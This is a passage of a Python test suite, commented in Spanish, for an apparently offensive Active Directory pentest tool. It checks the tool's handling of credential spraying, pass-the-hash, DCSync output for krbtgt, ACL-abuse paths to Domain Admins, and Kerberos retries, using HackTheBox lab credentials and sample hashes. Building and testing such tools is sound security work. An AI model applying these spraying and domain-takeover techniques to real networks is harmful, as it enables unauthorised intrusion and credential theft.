                       "LDAP x 389 DC \tTrustee (SID) : DOM\\CT059 (S-1-5-21-1130)")
        return 0, "LDAP x 389 DC [*] sin ACE"
    globals()["_run_capture_retry"] = _fake_daclread_wm
    _acl_wm = _fp("reuse-ldap", "x", [389])
    try:
        _surface_acl_abuse(_acl_wm, "FAKE_NXC", "172.16.7.3", "CT059", "p", False,
                           "inlanefreight.local", "dc=inlanefreight,dc=local",
                           ["-u", "CT059"], "-u CT059 -p '***'", set())
    finally:
        globals()["_run_capture_retry"] = _real_rcr_acl4
    assert any("Domain Admins" in t and "WriteMembers" in t for s, t in _acl_wm["findings"] if s == "critica"), _acl_wm["findings"]

    # BUG: ResetPassword aislado sobre la cuenta 'Administrator' (right GUID-específico, sin
    # GenericAll) → debe detectarse con la 2a pasada RIGHTS=ResetPassword. Es la ruta real del fix.
    _real_rcr_acl5 = _run_capture_retry

    def _fake_daclread_rp(cmd, timeout=None, quiet=False, **kw):
        s = " ".join(cmd)
        if "TARGET=Administrator" in cmd and "RIGHTS=ResetPassword" in s:
            return 0, ("LDAP x 389 DC ACE[2] info\nLDAP x 389 DC \tAccess mask : ControlAccess\n"
                       "LDAP x 389 DC \tObject type (GUID) : User-Force-Change-Password (...)\n"
                       "LDAP x 389 DC \tTrustee (SID) : DOM\\CT059 (S-1-5-21-1130)")
        return 0, "LDAP x 389 DC [*] sin ACE"
    globals()["_run_capture_retry"] = _fake_daclread_rp
    _acl_rp = _fp("reuse-ldap", "x", [389])
    try:
        _surface_acl_abuse(_acl_rp, "FAKE_NXC", "172.16.7.3", "CT059", "p", False,
                           "inlanefreight.local", "dc=inlanefreight,dc=local",
                           ["-u", "CT059"], "-u CT059 -p '***'", set())
    finally:
        globals()["_run_capture_retry"] = _real_rcr_acl5
    _acl_rp_crit = [t for s, t in _acl_rp["findings"] if s == "critica"]
    assert any("Administrator" in t and "ResetPassword" in t for t in _acl_rp_crit), _acl_rp_crit
    assert any("set password Administrator" in n for n in _acl_rp["next"])
    # _secretsdump_hash: DCSync-rights check (secretsdump.py -just-dc-user krbtgt) — mismo
    # formato 'usuario:RID:lm:nt:::' que _parse_nxc_sam; sin derechos, la cuenta pedida NUNCA
    # aparece en la salida (se queda en el error RPC de la fase DRSUAPI, no en una línea vacía).
    assert _secretsdump_hash(
        "[*] Using the DRSUAPI method to get NTDS.DIT secrets\n"
        "krbtgt:502:aad3b435b51404eeaad3b435b51404ee:7f8c53aa1f8c4e5b3b6a1d8e2f9c0a1b:::\n"
        "[*] Kerberos keys grabbed\n", "krbtgt") == "7f8c53aa1f8c4e5b3b6a1d8e2f9c0a1b"
    assert _secretsdump_hash("[-] RPC_S_ACCESS_DENIED", "krbtgt") is None
    assert _secretsdump_hash("", "krbtgt") is None
    # no confunde a OTRA cuenta con el mismo sufijo de nombre (p. ej. 'krbtgt' dentro de 'svc_krbtgt')
    assert _secretsdump_hash("svc_krbtgt:1105:aad3b435b51404eeaad3b435b51404ee:"
                             "00000000000000000000000000000000:::", "krbtgt") is None
    # _parse_adidnsdump_csv: DNS interno vía LDAP (records.csv) — cabecera y registros sin
    # resolver ('?,?') se descartan; formato confirmado en el código fuente de adidnsdump
    # (dnsdump.py): 'type,name,value' sin comillas/escapado.
    assert _parse_adidnsdump_csv(
        "type,name,value\n"
        "A,DC01,172.16.5.5\n"
        "CNAME,webmail,mail1.inlanefreight.local\n"
        "?,?,?\n"
    ) == [("A", "DC01", "172.16.5.5"), ("CNAME", "webmail", "mail1.inlanefreight.local")]
    assert _parse_adidnsdump_csv("") == []
    assert _parse_adidnsdump_csv("type,name,value\n") == []
    # recon web automatizado (solo lectura) + MongoDB, sin tocar la red
    assert _web_file_hit(200, "Error Log for SILO -- Powered by ELMAH", r"Error Log for|ELMAH")
    assert not _web_file_hit(200, "<html>404 personalizado</html>", r"Error Log for|ELMAH")
    assert not _web_file_hit(404, "Error Log for", r"Error Log for")
    assert _web_file_hit(200, "<configuration><connectionStrings>", r"<configuration|<\?xml")
    assert _dangerous_methods("OPTIONS, TRACE, GET, HEAD, POST") == ["TRACE"]
    assert set(_dangerous_methods("GET, PUT, DELETE, MOVE")) == {"PUT", "DELETE", "MOVE"}
    assert _dangerous_methods("GET, POST, HEAD") == []
    # _missing_security_headers: HSTS solo cuenta en https; X-Frame-Options Y CSP
    # frame-ancestors son intercambiables (falta solo si NINGUNA de las dos está);
    # con todo presente, no hay hallazgos.
    _msh_none = {"strict-transport-security": "max-age=31536000", "x-content-type-options": "nosniff",
                 "content-security-policy": "default-src 'self'; frame-ancestors 'self'",
                 "x-frame-options": "DENY"}
    assert _missing_security_headers("https", _msh_none) == []
    _msh_bare = _missing_security_headers("https", {})
    assert {lbl for lbl, _s, _w in _msh_bare} == {
        "HSTS (Strict-Transport-Security)", "X-Content-Type-Options", "Content-Security-Policy",
        "X-Frame-Options / CSP frame-ancestors"}
    assert all(sev in ("media", "info") for _l, sev, _w in _msh_bare)
    # N4: ningún texto 'why' debe llevar un tag HTML REAL (<iframe>/<p>/<u>/<sub>…): en un terminal
    # web o un visor Markdown el navegador lo interpreta y lo OCULTA ("embebible en un  ajeno" — el
    # <iframe> desaparecía). Los placeholders genéricos tipo <ip>/<dominio> (elementos desconocidos)
    # se dejan; aquí solo se veta lo que un navegador renderiza de verdad.
    _REAL_TAG_RX = re.compile(
        r"</?(iframe|script|style|sub|sup|p|u|b|i|s|em|strong|mark|small|br|hr|img|svg|a|div|span|"
        r"form|input|table|tr|td|th|li|ul|ol|h[1-6]|code|pre|kbd|var|object|embed|col)\b[^>]*>", re.I)
    assert not any(_REAL_TAG_RX.search(w) for _l, _s, w in _msh_bare), \
        [w for _l, _s, w in _msh_bare if _REAL_TAG_RX.search(w)]
    assert any("iframe" in w for _l, _s, w in _msh_bare)   # el concepto (clickjacking) sigue, sin los <>
    # HTTP puro (no https): HSTS no se pide (no tiene sentido sin TLS de por medio).
    _msh_http = _missing_security_headers("http", {})
    assert "HSTS (Strict-Transport-Security)" not in {lbl for lbl, _s, _w in _msh_http}
    # CSP con frame-ancestors cubre la falta de X-Frame-Options (no son hallazgos separados).
    assert "X-Frame-Options / CSP frame-ancestors" not in {
        lbl for lbl, _s, _w in _missing_security_headers(
            "https", {"content-security-policy": "frame-ancestors 'none'"})}
    for _grp, _lst in WEB_SENSITIVE.items():
        for _it in _lst:
            assert len(_it) == 3
    assert _mongo_ok('{ "databases": [ { "name": "admin" } ], "totalSize": 1 }')
    assert not _mongo_ok("MongoServerError: command listDatabases requires authentication")
    for _t, _v in TOOL_PKGS.items():
        assert len(_v) == 3 and isinstance(_v[2], tuple), f"TOOL_PKGS mal formado: {_t}"
    # droopescan: el tercer CMS (Drupal) ahora SÍ está en TOOL_PKGS, sin apt (pkg=None) y tag 'cms'
    # → preflight lo ve cuando --cms-scan (antes era invisible a --check-tools/--install-missing).
    assert TOOL_PKGS["droopescan"][0] is None and TOOL_PKGS["droopescan"][2] == ("cms",), TOOL_PKGS.get("droopescan")
    # hydra se ejecuta en la Fase 5d (creds), no en footprint → su tag debe ser 'creds', no 'foot'.
    assert TOOL_PKGS["hydra"][2] == ("creds",), TOOL_PKGS["hydra"]
    # have() memoizado + invalidación: tras instalar en preflight hay que vaciar la caché (si no, un
    # binario recién puesto se seguiría leyendo como ausente). Aquí solo se comprueba el contrato.
    assert hasattr(have, "cache_clear") and hasattr(have, "cache_info"), "have() debería estar memoizado"
    _invalidate_tool_caches()   # no debe lanzar
    assert have("nmap") == have("nmap")   # consistente (2ª lectura desde caché)
    # El argparser construye con epilog de ejemplos (RawDescriptionHelpFormatter) y acepta rangos en --port.
    _ap_sv = _build_argparser()
    assert _ap_sv.epilog and "sudo palantir" in _ap_sv.epilog and "--install-missing" in _ap_sv.epilog
    _ns_port = _ap_sv.parse_args(["10.0.0.1", "--port", "80,8000-8001"])
    assert _parse_ports(_ns_port.port) == [80, 8000, 8001]

    # Detección de DC + parseo de RID cycling (sin tocar la red)
    assert is_domain_controller([{"port": 445}, {"port": 88}])           # Kerberos → DC
    assert is_domain_controller([{"port": 389}, {"port": 139}])          # LDAP + SMB → DC
    assert is_domain_controller([{"port": 445}, {"port": 9389}])         # ADWS solo → DC
    assert not is_domain_controller([{"port": 445}, {"port": 139}])      # SMB solo → no
    assert not is_domain_controller([{"port": 80}, {"port": 22}])
    assert classify({"name": "mc-nmf", "port": 9389}) == "adws"
    assert classify({"name": "", "port": 9389}) == "adws"
    # Fase 5d: parse_provided_creds (user:pass, ':' en la pass, dedup) + dominio + sanitize + rpcdump
    import types as _types
    def _pc(**kw):   # args de sobra para parse_provided_creds/confirm_creds_spray (defaults razonables)
        kw.setdefault("user", None); kw.setdefault("password", None)
        kw.setdefault("user_list", None); kw.setdefault("pass_list", None)
        kw.setdefault("creds_file", None); kw.setdefault("jobs", 1)
        kw.setdefault("no_bruteforce", False); kw.setdefault("hash", None)
        return _types.SimpleNamespace(**kw)
    assert parse_provided_creds(_pc(user="alex", password="pw:1")) == [("alex", "pw:1")]
    assert parse_provided_creds(_pc()) == []
    # _unquote_cred: --user/--pass pegados entre comillas (de un .yml/writeup) pierden las comillas
    # envolventes — si no, shlex.quote los convierte en una maraña y nxc recibe la contraseña CON
    # comillas (operador: "porque tanta comilla", creds de HTB Authority 'T0mc@tAdm1n').
    assert _unquote_cred("'T0mc@tAdm1n'") == "T0mc@tAdm1n"
    assert _unquote_cred('"Welcome1"') == "Welcome1"
    assert _unquote_cred("Welcome1") == "Welcome1"            # sin comillas: intacto
    assert _unquote_cred("'solo-una") == "'solo-una"          # comilla sin pareja: NO se toca
    assert _unquote_cred("'") == "'" and _unquote_cred("") == "" and _unquote_cred(None) is None
    assert _unquote_cred("O'Brien") == "O'Brien"              # comilla interior: intacta
    assert parse_provided_creds(_pc(user="admin", password="'T0mc@tAdm1n'")) == [("admin", "T0mc@tAdm1n")]
    # --hash/-H (pass-the-hash): el "secreto" suelto pasa a ser el hash (el par sigue siendo (user, secreto))
    assert parse_provided_creds(_pc(user="evil", hash="31d6cfe0d16ae931b73c59d7e0c089c0")) == \
        [("evil", "31d6cfe0d16ae931b73c59d7e0c089c0")]

    def _tmpfile(text):
        f = tempfile.NamedTemporaryFile("w", delete=False, encoding="utf-8")
        f.write(text); f.close()
        return f.name

    # --user-list/-U + --pass-list/-P: CRUZAN las dos listas (todas las combinaciones)
    _ul = _tmpfile("alice\n# comentario\nbob\n\n")
    _pl = _tmpfile("Summer2024\nWinter2024\n")
    assert _read_cred_list(_ul, "--user-list") == ["alice", "bob"]   # '#' y líneas vacías fuera
    # creds-file con el valor entre comillas: se limpia igual (misma maraña en la Fase 5d que --pass).
    _cfq = _tmpfile("admin:'T0mc@tAdm1n'\n")
    assert parse_provided_creds(_pc(creds_file=_cfq)) == [("admin", "T0mc@tAdm1n")]
    assert set(parse_provided_creds(_pc(user_list=_ul, pass_list=_pl))) == {
        ("alice", "Summer2024"), ("alice", "Winter2024"), ("bob", "Summer2024"), ("bob", "Winter2024")}
    # solo -U (sin -P ni --pass): cada usuario de la lista, contraseña vacía
    assert set(parse_provided_creds(_pc(user_list=_ul))) == {("alice", ""), ("bob", "")}
    # solo -P (sin -U ni --user): no hay a quién probarlo, lista vacía (hace falta un usuario)
    assert parse_provided_creds(_pc(pass_list=_pl)) == []
    # -U cruzada con un --pass suelto (no con -P): mismo password para cada usuario de la lista
    assert set(parse_provided_creds(_pc(user_list=_ul, password="x"))) == {("alice", "x"), ("bob", "x")}
    # Windows: usuarios case-insensitive → 'Fiona'/'fiona' colapsan (no duplican intentos ni hallazgos); en Linux NO
    assert _dedup_ci(["Fiona", "fiona", "John", "FIONA", "john"]) == ["Fiona", "John"]
    _ulc = _tmpfile("Fiona\nfiona\nJohn\n")
    assert set(parse_provided_creds(_pc(user_list=_ulc, password="x"), windows=True)) == {("Fiona", "x"), ("John", "x")}
    assert set(parse_provided_creds(_pc(user_list=_ulc, password="x"))) == {("Fiona", "x"), ("fiona", "x"), ("John", "x")}  # sin windows (Linux): no colapsa
    os.unlink(_ulc)
    # #54: --no-bruteforce con AMBAS listas empareja 1:1 SIN aplicar el dedup case-insensitive antes
    # del zip (que descuadraba cada par y perdía la última contraseña). windows=True.
    _u54f, _p54f = _tmpfile("Fiona\nfiona\nBob\n"), _tmpfile("p1\np2\np3\n")
    _c54, _, _ = _user_pass_combos(_pc(user_list=_u54f, pass_list=_p54f, no_bruteforce=True), windows=True)
    assert _c54 == [("Fiona", "p1"), ("fiona", "p2"), ("Bob", "p3")], _c54
    os.unlink(_u54f); os.unlink(_p54f)
    # #49: el test de login MySQL lleva --skip-ssl (igual que la enum), para no fallar por TLS.
    _real_have49, _real_rc49 = globals()["have"], run_capture
    globals()["have"], globals()["run_capture"] = (lambda *_a, **_k: True), (lambda cmd, timeout=None, **kw: (0, "1"))
    try:
        _ok49, _shown49, _out49 = _db_cred_test("mysql", "1.2.3.4", 3306, "root", "pw")
    finally:
        globals()["have"], globals()["run_capture"] = _real_have49, _real_rc49
    assert "--skip-ssl" in _shown49, _shown49
    # se combina con --creds-file (pares explícitos, SIN cruzar) sin perder ninguno
    _cf = _tmpfile("carol:Pass123\n")
    _merged = parse_provided_creds(_pc(user_list=_ul, pass_list=_pl, creds_file=_cf))
    assert ("carol", "Pass123") in _merged and len(_merged) == 5   # 4 cruzadas + 1 del creds-file
    for _f in (_ul, _pl, _cf):
        os.unlink(_f)
    assert _read_cred_list("/no/existe/lista.txt", "--user-list") == []   # fichero ausente: avisa, no peta

    # --no-bruteforce: empareja línea a línea (users[i] con passwords[i]) en vez de cruzar
    _ulb = _tmpfile("alice\nbob\n")
    _plb = _tmpfile("alice\nbob\n")   # mismo contenido que _ulb: contraseña = usuario
    assert set(parse_provided_creds(_pc(user_list=_ulb, pass_list=_plb, no_bruteforce=True))) == \
        {("alice", "alice"), ("bob", "bob")}   # NO (alice,bob)/(bob,alice): eso sería el cruce
    # listas de distinta longitud: avisa y empareja solo hasta la más corta, no peta
    _plb_short = _tmpfile("soloUna\n")
    assert parse_provided_creds(_pc(user_list=_ulb, pass_list=_plb_short, no_bruteforce=True)) == \
        [("alice", "soloUna")]
    # --no-bruteforce sin las DOS listas de fichero (solo -U, con --pass suelto): sin efecto, sigue cruzando
    assert set(parse_provided_creds(_pc(user_list=_ulb, password="x", no_bruteforce=True))) == \
        {("alice", "x"), ("bob", "x")}
    for _f in (_ulb, _plb, _plb_short):
        os.unlink(_f)

    # _probe_lockout_policy: sin nxc instalado, best-effort y sin tocar la red
    _real_nxc_bin = nxc_bin
    globals()["nxc_bin"] = lambda: None
    try:
        # Ahora devuelve 4-tupla (…, raw_out) para que confirm_creds_spray reuse la salida de --pass-pol.
        assert _probe_lockout_policy("10.0.0.1") == (False, None, "nxc/netexec no está instalado", "")
    finally:
        globals()["nxc_bin"] = _real_nxc_bin
    # Con nxc presente: la salida cruda de --pass-pol se devuelve como 4º elemento y marca el lockout.
    _real_nxc_bin_pl, _real_rc_pl = nxc_bin, run_capture
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["run_capture"] = lambda *a, **k: (0, "SMB 10.0.0.1 445 DC [+] Account Lockout Threshold: 5")
    try:
        _plok = _probe_lockout_policy("10.0.0.1")
        assert _plok[0] is True and _plok[1] is True and "Threshold: 5" in _plok[3], _plok
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin_pl, _real_rc_pl

    # _parse_nxc_bulk_successes: varias líneas de éxito en una sola salida de nxc en modo
    # bulk — Pwn3d!/normal/sin-usuario-parseable/fallo, todo en el mismo texto. También
    # extrae la contraseña ganadora (necesaria para encadenar el volcado SAM/LSA automático
    # sin tener que volver a probar la lista entera).
    _bulk_out = (
        "SMB  10.0.0.1 445 DC01 [+] CORP\\alice:Summer2024 (Pwn3d!)\n"
        "SMB  10.0.0.1 445 DC01 [-] CORP\\bob:Winter2024 STATUS_LOGON_FAILURE\n"
        "SMB  10.0.0.1 445 DC01 [+] CORP\\carol:Spring2024\n"
        "SMB  10.0.0.1 445 DC01 [+] formato-inesperado-sin-usuario\n"
    )
    _hits = _parse_nxc_bulk_successes(_bulk_out)
    assert len(_hits) == 3   # el STATUS_LOGON_FAILURE no cuenta como éxito
    assert {"user": "alice", "password": "Summer2024", "pwn3d": True} in _hits
    assert {"user": "carol", "password": "Spring2024", "pwn3d": False} in _hits
    assert any(h["user"] is None and h["password"] is None for h in _hits)   # línea con [+] pero sin patrón usuario:pass → no se pierde, ambos None
    assert _parse_nxc_bulk_successes("nada por aquí") == []
    # Contraseña con ESPACIOS (línea de wordlist sin limpiar, «Windows Creds») → NO se trunca en el
    # primer espacio; y el guest-mapping « (Guest)» NO cuenta como login real (falso positivo).
    _sp = _parse_nxc_bulk_successes(
        "SMB 10.0.0.1 445 WIN [+] WIN\\john:Windows Creds\n"
        "SMB 10.0.0.1 445 WIN [+] WIN\\dave:correct horse battery (Pwn3d!)\n"
        "SMB 10.0.0.1 445 WIN [+] WIN\\simon:loquesea (Guest)\n")
    assert {"user": "john", "password": "Windows Creds", "pwn3d": False} in _sp
    assert {"user": "dave", "password": "correct horse battery", "pwn3d": True} in _sp
    assert not any(h["user"] == "simon" for h in _sp)   # (Guest) descartado

    # ── guest-mapping (map to guest = Bad User) tratado como falso positivo en TODAS las rutas ──
    _real_rc_gm = run_capture
    # #53: _nxc_try_cred — una credencial REAL del pool marcada (Guest) NO es login válido.
    globals()["run_capture"] = lambda *a, **kw: (0, "SMB 10.0.0.1 445 WIN [+] WIN\\admin:pw (Guest)")
    try:
        _ok_gm, _pwn_gm, _so_gm, _sh_gm = _nxc_try_cred("FAKE_NXC", "smb", "10.0.0.1", "admin", "pw", False, False, 445, 445)
    finally:
        globals()["run_capture"] = _real_rc_gm
    assert _ok_gm is False and _pwn_gm is False, (_ok_gm, _pwn_gm)
    # _nxc_login_ok: helper compartido = _nxc_ok sin guest-mapping (un solo punto para el chequeo).
    assert _nxc_login_ok("SMB x 445 WIN [+] WIN\\u:p") is True
    assert _nxc_login_ok("SMB x 445 WIN [+] WIN\\u:p (Guest)") is False
    assert _nxc_login_ok("SMB x 445 WIN [-] WIN\\u:p STATUS_LOGON_FAILURE") is False
    # _rdp_credssp_indeterminate: nxc usa aardwolf (reimplementación RDP/CredSSP en Python puro)
    # para RDP, no FreeRDP — contra CredSSP/TLS legacy (Windows Server 2016/2012, NLA desactivada)
    # falla verificando el servidor ANTES de comprobar la contraseña. Caso real: 'wade:parzival'
    # (correcta, confirmada con xfreerdp) dio este error con nxc; NO es un rechazo de credencial.
    assert _rdp_credssp_indeterminate("rdp", "RDP x 3389 X [-] CredSSP - Server verification failed!") is True
    assert _rdp_credssp_indeterminate("rdp", "RDP x 3389 X [-] STATUS_LOGON_FAILURE") is False   # rechazo normal
    assert _rdp_credssp_indeterminate("smb", "CredSSP - Server verification failed!") is False   # solo aplica a RDP
    assert _rdp_credssp_indeterminate("rdp", "") is False
    # Segundo caso real (HTB Airways): 'KioskUser:K!0sk2026#' (correcta, confirmada con
    # xfreerdp /sec:rdp) dio SSL_NOT_ALLOWED_BY_SERVER con nxc tras el aviso de nla:False.
    assert _rdp_credssp_indeterminate(
        "rdp", "[*] Probably old, doesn't not support HYBRID or HYBRID_EX (nla:False)\n"
        "RDP 10.129.1.42 3389 WIN [-] None\\KioskUser:K!0sk2026# "
        "(Server refused our connection request! Reason: SSL_NOT_ALLOWED_BY_SERVER)") is True
    assert _rdp_credssp_indeterminate("smb", "SSL_NOT_ALLOWED_BY_SERVER") is False   # solo aplica a RDP
    # _ntlm_restricted_indeterminate + _nxc_kerberos_retry_cmd: STATUS_NOT_SUPPORTED en SMB/LDAP/
    # WinRM/MSSQL NO es un STATUS_LOGON_FAILURE normal. Caso real (HTB Voleur, en vivo):
    # 'ryan.naylor:HollowOct31Nyt' (CORRECTA, confirmada después) dio este error con NTLM — el DC
    # tenía NTLM restringido (GPO 'Restrict NTLM'); con /etc/krb5.conf + reloj sincronizado + '-k'
    # la MISMA IP como target (sin FQDN, sin --kdcHost, sin -d) autenticó.
    assert _ntlm_restricted_indeterminate(
        "smb", "SMB 10.0.0.1 445 DC [-] voleur.htb\\ryan.naylor:HollowOct31Nyt "
        "STATUS_NOT_SUPPORTED (The request is not supported.)") is True
    assert _ntlm_restricted_indeterminate("smb", "SMB 10.0.0.1 445 DC [-] STATUS_LOGON_FAILURE") is False   # rechazo normal
    assert _ntlm_restricted_indeterminate("rdp", "STATUS_NOT_SUPPORTED") is False   # RDP no pasa por aquí
    assert _ntlm_restricted_indeterminate("ldap", "STATUS_NOT_SUPPORTED") is True
    assert _ntlm_restricted_indeterminate("smb", "") is False
    # _winrm_ntlm_only_indeterminate: caso APARTE, confirmado en vivo (HTB Voleur) — el módulo
    # WinRM de nxc no sabe hablar Kerberos (limitación del CLIENTE, no del DC) y lo dice en su
    # propia salida, sin STATUS_NOT_SUPPORTED por ningún lado; «svc_ldap»/«svc_iis» YA
    # confirmadas válidas por Kerberos vía LDAP/SMB fallaban así por WinRM.
    assert _winrm_ntlm_only_indeterminate(
        "winrm", "WINRM 10.129.232.130 5985 10.129.232.130 hostname=10.129.232.130, kerberos=False, "
        "ipv6=False, link-local ipv6=False\nThis may indicate NTLM is not supported and nxc\n"
        "winrm only support NTLM currently\n[-] voleur.htb\\svc_ldap:M1XyC9pW7qT5Vn") is True
    assert _winrm_ntlm_only_indeterminate("smb", "winrm only support NTLM currently") is False   # solo WinRM
    assert _winrm_ntlm_only_indeterminate("winrm", "STATUS_LOGON_FAILURE") is False   # rechazo normal
    assert _winrm_ntlm_only_indeterminate("winrm", "") is False
    _krb_retry = _nxc_kerberos_retry_cmd("nxc", "smb", "10.129.232.130", "ryan.naylor",
                                          "HollowOct31Nyt", False, "voleur.htb")
    assert "/etc/krb5.conf" in _krb_retry and "default_realm = VOLEUR.HTB" in _krb_retry, _krb_retry
    assert "kdc = NETBIOS-DEL-DC.voleur.htb" in _krb_retry, _krb_retry
    assert "sudo ntpdate 10.129.232.130" in _krb_retry, _krb_retry
    # IP sola como target, sin '--kdcHost'/'-d' (confirmado en vivo que sobran una vez krb5.conf+reloj están listos)
    assert "nxc smb 10.129.232.130 -u ryan.naylor -p HollowOct31Nyt -k" in _krb_retry, _krb_retry
    assert "--kdcHost" not in _krb_retry and " -d " not in _krb_retry, _krb_retry
    # el bloque tras el texto explicativo debe ser bash VÁLIDO (antes: '&&' al inicio de línea → rc 2)
    _krb_body = _krb_retry.split("): ", 1)[1]
    _bn = subprocess.run(["bash", "-n"], input=_krb_body, text=True, capture_output=True)
    assert _bn.returncode == 0, (_bn.stderr, _krb_body)
    # provided_creds_check (1-a-1): el CredSSP de aardwolf por RDP genera un hallazgo 'media' +
    # next-step de verificación manual con xfreerdp, en vez de descartar la credencial en silencio
    # como si fuera un rechazo real (antes: ok=False y punto, sin ninguna señal distinta).
    _real_nxc_bin_rdp, _real_rc_rdp = nxc_bin, run_capture
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (
        1, "RDP         10.0.0.1  3389   WIN         [-] WIN\\wade:parzival CredSSP - Server verification failed!")
    try:
        _rdp_res = provided_creds_check("10.0.0.1", [{"port": 3389, "name": "ms-wbt-server"}], [("wade", "parzival")])
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin_rdp, _real_rc_rdp
    _rdp_fp = next(r for r in _rdp_res if r["proto"] == "reuse-rdp")
    assert any(s == "media" and "CredSSP" in t and "aardwolf" in t for s, t in _rdp_fp["findings"])
    assert any("xfreerdp" in n and "/u:wade" in n and "/p:parzival" in n and "/sec:rdp" in n for n in _rdp_fp["next"])
    assert not any("credencial aportada válida" in t for _s, t in _rdp_fp["findings"])   # NUNCA se afirma válida sin confirmarlo
    # _rdp_bin: en Kali actual FreeRDP es 'xfreerdp3'; se prefiere si está, con fallback a 'xfreerdp'.
    _real_have_rdp = globals()["have"]
    try:
        globals()["have"] = lambda t: t == "xfreerdp3"
        assert _rdp_bin() == "xfreerdp3"
        globals()["have"] = lambda t: t == "xfreerdp"       # caja legacy (freerdp2)
        assert _rdp_bin() == "xfreerdp"
        globals()["have"] = lambda t: False                 # ninguno → fallback al clásico
        assert _rdp_bin() == "xfreerdp"
    finally:
        globals()["have"] = _real_have_rdp
    # mismo camino, pero con el error SSL_NOT_ALLOWED_BY_SERVER (segundo caso real, HTB Airways)
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (
        1, "[*] Probably old, doesn't not support HYBRID or HYBRID_EX (nla:False)\n"
        "RDP         10.129.1.42  3389   WIN         [-] None\\KioskUser:K!0sk2026# "
        "(Server refused our connection request! Reason: SSL_NOT_ALLOWED_BY_SERVER)")
    try:
        _rdp_res3 = provided_creds_check("10.129.1.42", [{"port": 3389, "name": "ms-wbt-server"}], [("KioskUser", "K!0sk2026#")])
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin_rdp, _real_rc_rdp
    _rdp_fp3 = next(r for r in _rdp_res3 if r["proto"] == "reuse-rdp")
    assert any(s == "media" and "SSL_NOT_ALLOWED_BY_SERVER" in t for s, t in _rdp_fp3["findings"])
    assert any("xfreerdp" in n and "/u:KioskUser" in n and "/sec:rdp" in n and "/cert:ignore" in n for n in _rdp_fp3["next"])
    assert not any("credencial aportada válida" in t for _s, t in _rdp_fp3["findings"])
    # un rechazo RDP normal (STATUS_LOGON_FAILURE) NO dispara el aviso de CredSSP
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (
        1, "RDP         10.0.0.1  3389   WIN         [-] WIN\\wade:Parzival STATUS_LOGON_FAILURE")
    try:
        _rdp_res2 = provided_creds_check("10.0.0.1", [{"port": 3389, "name": "ms-wbt-server"}], [("wade", "Parzival")])
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin_rdp, _real_rc_rdp
    _rdp_fp2 = next(r for r in _rdp_res2 if r["proto"] == "reuse-rdp")
    assert not any("CredSSP" in t for _s, t in _rdp_fp2["findings"])
    # provided_creds_check (1-a-1): STATUS_NOT_SUPPORTED en SMB → hallazgo 'media' + next-step de
    # reintento por Kerberos (NTLM restringido en el DC), en vez de descartar la credencial en
    # silencio como si fuera un rechazo real. Caso real (HTB Voleur): 'ryan.naylor:HollowOct31Nyt'
    # era la credencial CORRECTA (confirmada después con /etc/krb5.conf + ntpdate + 'nxc smb -k').
    _real_nxc_bin_ns, _real_rc_ns = nxc_bin, run_capture
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (
        1, "SMB         10.129.232.130  445    DC               [-] voleur.htb\\ryan.naylor:HollowOct31Nyt "
        "STATUS_NOT_SUPPORTED (The request is not supported.)")
    try:
        _ns_res = provided_creds_check("10.129.232.130", [{"port": 445, "name": "microsoft-ds"}],
                                        [("ryan.naylor", "HollowOct31Nyt")], domain="voleur.htb")
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin_ns, _real_rc_ns
    _ns_fp = next(r for r in _ns_res if r["proto"] == "reuse-smb")
    assert any(s == "media" and "STATUS_NOT_SUPPORTED" in t and "Restrict NTLM" in t for s, t in _ns_fp["findings"])
    assert any("/etc/krb5.conf" in n and "smb 10.129.232.130 -u ryan.naylor -p HollowOct31Nyt -k" in n
               for n in _ns_fp["next"])
    assert not any("credencial aportada válida" in t for _s, t in _ns_fp["findings"])
    # _krb5_conf_content: texto puro de /etc/krb5.conf para el reintento con '-k'. SIN dc_host
    # (fallback, caso de no haber podido capturar el FQDN del DC en este punto del run): kdc/
    # admin_server = la IP, mejor esfuerzo sin ese dato.
    _k5 = _krb5_conf_content("voleur.htb", "10.129.232.130")
    assert "default_realm = VOLEUR.HTB" in _k5, _k5
    assert "kdc = 10.129.232.130" in _k5 and "admin_server = 10.129.232.130" in _k5, _k5
    assert "dns_lookup_realm = false" in _k5 and "dns_lookup_kdc = false" in _k5, _k5
    assert ".voleur.htb = VOLEUR.HTB" in _k5 and "voleur.htb = VOLEUR.HTB" in _k5, _k5
    # CON dc_host (camino normal): kdc/admin_server = el FQDN del DC, NO la IP — bug real
    # (operator-reported en vivo, 2ª confirmación HTB Voleur): un literal de IP ahí sigue dando
    # NT_STATUS_NOT_SUPPORTED contra nxc/impacket (su propia implementación de Kerberos en Python,
    # no las librerías del sistema), solo se arregla con FQDN.
    _k5f = _krb5_conf_content("voleur.htb", "10.129.232.130", dc_host="DC.voleur.htb")
    assert "kdc = dc.voleur.htb" in _k5f and "admin_server = dc.voleur.htb" in _k5f, _k5f
    assert "10.129.232.130" not in _k5f, _k5f   # la IP no debe colarse en kdc/admin_server
    # provided_creds_check (1-a-1), "que palantir haga todo solo": el MISMO STATUS_NOT_SUPPORTED de
    # arriba, pero ahora con el arreglo automático (_kerberos_fallback) consiguiendo autenticar por
    # Kerberos — krb5.conf (maybe_setup_krb5, monkeypatcheada: su propia escritura real a disco NO
    # se testea aquí, igual que maybe_add_hosts — ver su docstring) + reintento con '-k' con ÉXITO.
    # Comprueba que use_krb se propaga: (1) el hallazgo de "arreglado solo", (2) el next-step de
    # _cred_use_cmd para la credencial ya lleva '-k', (3) _creds_enum (vía el closure A()) también
    # añade '-k' al resto de la enumeración (shares/--users/…), no solo al login.
    _real_msk = maybe_setup_krb5
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["maybe_setup_krb5"] = lambda res, ip, domain, dc_host=None: True

    def _fake_rc_krb_ok(cmd, timeout=None, **kw):
        if "-k" in cmd:
